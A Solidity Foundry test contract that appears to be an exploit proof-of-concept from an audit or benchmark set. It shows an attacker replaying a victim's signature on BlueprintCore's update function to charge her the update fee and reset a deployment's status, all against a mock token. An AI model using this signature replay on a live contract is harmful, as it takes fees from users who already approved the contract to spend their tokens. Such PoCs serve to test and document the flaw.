// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_112_L11_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    uint256 private constant UPDATE_COST = 100;
    string private constant CONFIG = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    address private alice;
    address private bob;
    address private worker;
    bytes32 private pid;

    function exploit() internal override {
        alice = vm.addr(PK);
        bob = address(0xB0B);
        worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        pid = keccak256("replay-project");

        _setup();
        (bytes32 requestID, bytes memory sig) = _createAgent();
        _workerProof(requestID);

        _victim(alice);
        _attacker(bob);

        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, CONFIG, sig
        );

        assertEq(
            mockToken.balanceOf(alice),
            beforeBal - UPDATE_COST,
            "victim did not lose update fee"
        );

        (BlueprintCore.Status status, ) = blueprint.requestDeploymentStatus(requestID);
        assertEq(
            uint256(status),
            uint256(BlueprintCore.Status.Pickup),
            "status not reset to Pickup"
        );

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, "old-proof");
        assertEq(
            blueprint.getDeploymentProof(requestID),
            "old-proof",
            "old proof not resubmitted"
        );

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private returns (bytes32 requestID, bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(alice);
        requestID = blueprint.createAgentWithTokenWithSig(
            pid, CONFIG, worker, SERVER, address(mockToken), sig
        );
    }

    function _workerProof(bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, requestID, "proof1");
    }
}
